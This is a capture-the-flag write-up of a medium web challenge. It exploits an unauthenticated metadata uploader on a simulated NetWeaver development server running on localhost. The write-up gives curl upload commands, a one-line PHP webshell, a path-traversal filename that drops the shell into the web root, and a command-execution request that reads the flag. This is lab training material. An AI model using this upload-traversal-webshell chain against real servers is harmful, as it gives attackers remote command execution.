# Metadata Uploader Writeup

*web: medium*

## 1. Initial Recon

NetWeaver development server console. the alert on the page says the Metadata Uploader accepts model metadata without a session so build agents can publish before SSO is up.

the endpoint table on the page:

```
endpoint: /developmentserver/metadatauploader
method: POST multipart/form-data
CLIENT: 1
OVERWRITE: true
FILENAME: stored under the upload root
```

the System card shows:

```
Upload root: /var/www/data/uploads
Document root: /var/www/html
```

so uploads land in `/var/www/data/uploads` which is one level above `/var/www/data`... and the document root is `/var/www/html`. meaning from uploads we can go `../html`.

![metadata uploader console](screenshots/01-console.png)

## 2. Testing the Uploader

posted a test file first:

```
$ curl -F "CLIENT=1" -F "OVERWRITE=true" -F "FILENAME=test.txt" -F "uploadedFile=@test.txt" http://localhost:8109/developmentserver/metadatauploader
{"status":"stored","size":28}
```

the handler just does `$target = UPLOAD_ROOT . '/' . $name;` with no sanity check on FILENAME, so it writes wherever the name points. `mkdir(dirname($target))` is even called for us.

## 3. Traversal + Webshell

made a tiny shell:

```php
<?php system($_GET["c"]); ?>
```

uploaded with `FILENAME=../../html/nwsh.php`:

```
$ curl -F "CLIENT=1" -F "OVERWRITE=true" -F "FILENAME=../../html/nwsh.php" -F "uploadedFile=@nwsh.php" http://localhost:8109/developmentserver/metadatauploader
{"status":"stored","size":28}
```

`/var/www/data/uploads/../../html/nwsh.php` lands at `/var/www/html/nwsh.php`.

## 4. Flag

```
http://localhost:8109/nwsh.php?c=cat /var/www/flag.txt
```

![webshell flag output](screenshots/02-shell-flag.png)

```
rectf26{un4uth_upl04d_plu5_tr4v3rs4l_plu5_w3b5h3ll}
```

unauthenticated upload + filename traversal + webshell, exactly what the flag says.
